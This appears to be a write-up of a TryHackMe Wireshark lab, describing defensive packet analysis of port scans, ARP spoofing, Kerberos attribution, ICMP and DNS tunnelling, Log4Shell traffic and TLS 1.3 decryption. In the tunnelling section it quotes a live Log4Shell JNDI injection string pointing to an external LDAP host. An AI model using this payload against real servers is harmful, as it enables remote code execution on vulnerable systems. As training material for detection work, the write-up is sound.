# Network Traffic Analysis & Protocol Forensics with Wireshark

**Platform:** TryHackMe — *Wireshark: Traffic Analysis*  
**Focus Areas:** Reconnaissance Detection, ARP Spoofing / MITM Credential Triage, Host Attribution, Covert Tunneling (ICMP & DNS), Log4Shell Payload Analysis, and TLS 1.3 Decryption  
**Tools Used:** Wireshark, CyberChef, Linux CLI (`grep`, `base64`)

---

## Executive Summary

This investigation covers end-to-end packet-level network forensics across multiple simulated enterprise security incidents. Rather than relying solely on raw packet counts or automated signatures, each capture was analyzed by pairing targeted Wireshark display filters with manual payload inspection, custom protocol columns, and session key decryption.

### Core Analyst Takeaway
> **Display filters narrow the haystack, but manual payload inspection finds the needle.** Wireshark functions as a deep packet analyzer rather than an automated IDS/IPS—validating underlying TCP states, HTTP form bodies, and decrypted streams is essential to eliminate false positives before escalating alerts.

---

## Key Investigation Findings & Evidence

### 1. Network Reconnaissance & Port Scan Differentiation
* **TCP Connect vs. Half-Open SYN Scans:** Contrasted completed 3-way handshakes (`SYN` → `SYN-ACK` → `ACK` → `[RST, ACK]`, `Win=62727`) against half-open `SYN` scans (`SYN` → `SYN-ACK` → `[RST]`, `Win=1024`) across 1,000 targeted ports.
* **Service Port Triage (Port 80):** Verified both `TCP Connect` and `TCP SYN` probe sequences targeting HTTP port `80`.
* **UDP Port Enumeration (`55–70`):** Isolated open/filtered UDP port `68` (zero error replies) against closed ports `67` and `69` (`ICMP Destination unreachable — Port unreachable`).

![TCP Connect Scan Filter](screenshots/01-wireshark-tcp-connect-scan.jpg)
![Port 80 Scan Handshakes](screenshots/02-wireshark-port80-handshakes.jpg)
![UDP Port 68 Enumeration](screenshots/03-wireshark-udp-port68.jpg)

---

### 2. ARP Spoofing & Man-in-the-Middle (MITM) Credential Triage
* **Rogue Host Identification:** Isolated an ARP sweep originating from attacker MAC `00:0c:29:e2:18:b4` (`295` ARP requests).
* **False-Positive Elimination via Manual Inspection:** Filtering `http.request.method == "POST"` initially returned **10** packets. Manually expanding `HTML Form URL Encoded` payloads revealed:
  * **2 packets** sent to non-login endpoints (`/secured/newuser.php` and `/comment.php`).
  * **1 packet** (Frame `#1226`, 711 bytes) containing an empty form submission (`uname=&pass=`).
  * **1 packet** (Frame `#1446`) containing a dummy test account (`test_THM_test` / `insecurepw`).
  * **2 packets** (Frames `#1272` and `#1280`, 0.01s apart) representing duplicate retransmissions.
  * **Result:** Isolated **6** verified, unique credential leaks from the 10 raw `POST` frames.

![HTTP MITM Form Payload Inspection](screenshots/04-wireshark-mitm-credentials.jpg)

---

### 3. Active Directory & Network Host Attribution
* **Kerberos Principal Mapping:** Filtered Kerberos authentication traffic (`kerberos.CNameString == "u5"` and `kerberos.CNameString contains "$"`) within realm `DENYDC.COM` to attribute user `u5` to workstation IP `10[.]1[.]12[.]2` and identify domain host account `xp1$`.

![Kerberos Host Attribution](screenshots/05-wireshark-kerberos-host-attribution.jpg)

---

### 4. Covert Tunneling & Application-Layer Exploit Detection
* **ICMP Tunneling:** Filtered oversized echo packets (`icmp && frame.len > 100`) and inspected the ASCII packet bytes pane on Frame `#42`, uncovering an encapsulated `SSH-2.0-OpenSSH` banner hidden inside ICMP payloads (`ptunnel`).
* **DNS Data Exfiltration:** Filtered anomalous query lengths (`dns.flags.response == 0 && dns.qry.name.len > 30`), identifying `5,078` high-entropy hex-encoded `MX`, `TXT`, and `CNAME` queries streaming data out to `dataexfil[.]com`.
* **HTTP Anomaly & Log4Shell Hunting:** Applied `User-Agent` as a custom column to spot scanner tooling (`Nmap Scripting Engine`, `wfuzz/2.4`) and typosquatted browser strings, and isolated live `${jndi:ldap://45.137.21.9:1389/...}` Log4Shell injection payloads (Packet `41`).

![ICMP SSH Tunneling Detection](screenshots/06-wireshark-icmp-tunneling.jpg)
![DNS Exfiltration Traffic](screenshots/07-wireshark-dns-tunneling.jpg)
![HTTP User-Agent & Log4j Detection](screenshots/08-wireshark-http-useragent-log4j.jpg)

---

### 5. TLS 1.3 Decryption & HTTP/2 Object Extraction
To inspect encrypted `TLSv1.3` sessions using captured Pre-Master Secret session keys (`SSLKEYLOGFILE`):
1. Navigated to **Edit → Preferences → Protocols → TLS**.
2. Attached **`KeysLogFile.txt`** under **(Pre)-Master-Secret log filename**.
3. Filtered decrypted traffic with **`http2`** (`115` frames), revealing HTTP/2 `:authority` headers (`safebrowsing[.]googleapis[.]com`) and **Decrypted TLS** payload tabs.
4. Used **File → Export Objects → HTTP** to extract reassembled plain-text responses (`situla.bitbit.net`, Packet `1644`) where gzip compression obscured inline string searches.

![TLS 1.3 Decryption to HTTP/2](screenshots/09-wireshark-tls-decryption-http2.jpg)

---

### 6. Automated Credential Harvesting & Containment Rules
* **Credential Auditing (`Tools → Credentials` & `ftp.request.command == "PASS"`):** Audited cleartext HTTP Basic Auth (Packet `237`) and FTP brute-force sequences (`10.234.125.254` → `10.121.70.151`), pinpointing an anomalous blank password submission at Packet `170`.
* **Firewall Rule Generation (`Tools → Firewall ACL Rules`):** Generated ready-to-deploy `IPFirewall (ipfw)` deny/allow rules directly from malicious packet headers (`Packet 99` and `Packet 231`) for rapid host containment.

![Automated Credential Harvesting](screenshots/10-wireshark-credentials-and-acl.jpg)

---

## Wireshark Display Filter Reference

| Investigation Objective | Wireshark Display Filter |
| :--- | :--- |
| TCP Connect Scan (`Win > 1024`) | `tcp.flags.syn==1 and tcp.flags.ack==0 and tcp.window_size > 1024` |
| Half-Open TCP SYN Scan (`Win <= 1024`) | `tcp.flags.syn==1 and tcp.flags.ack==0 and tcp.window_size <= 1024` |
| Closed UDP Port Replies | `icmp.type == 3 && icmp.code == 3` |
| HTTP Form Submissions | `http.request.method == "POST"` |
| Kerberos Machine Accounts | `kerberos.CNameString contains "$"` |
| Oversized ICMP Tunnel Frames | `icmp && frame.len > 100` |
| Long DNS Exfiltration Queries | `dns.flags.response == 0 && dns.qry.name.len > 30` |
| Log4Shell JNDI Payloads | `http contains "jndi"` |
| Decrypted HTTP/2 Traffic | `http2` / `http2.data.data` |
| FTP Password Attempts | `ftp.request.command == "PASS"` |

---

## Operational Security (OPSEC) & Artifact Handling Notes
* **Static Triage vs. Detonation:** Raw email archives (`.eml`) exported via plain-text redirection (`pbpaste > file.eml`) are safe to inspect passively in cloud triage tools (`PhishTool`, `CyberChef`) or via SHA256 hash lookups (`VirusTotal`), but embedded attachments must never be opened outside an isolated sandbox VM.
* **Data Privacy Boundary:** In production SOC environments, internal emails, PII, and proprietary captures must never be uploaded to public third-party analysis platforms—always use approved internal sandboxes and SIEM/SOAR tooling.
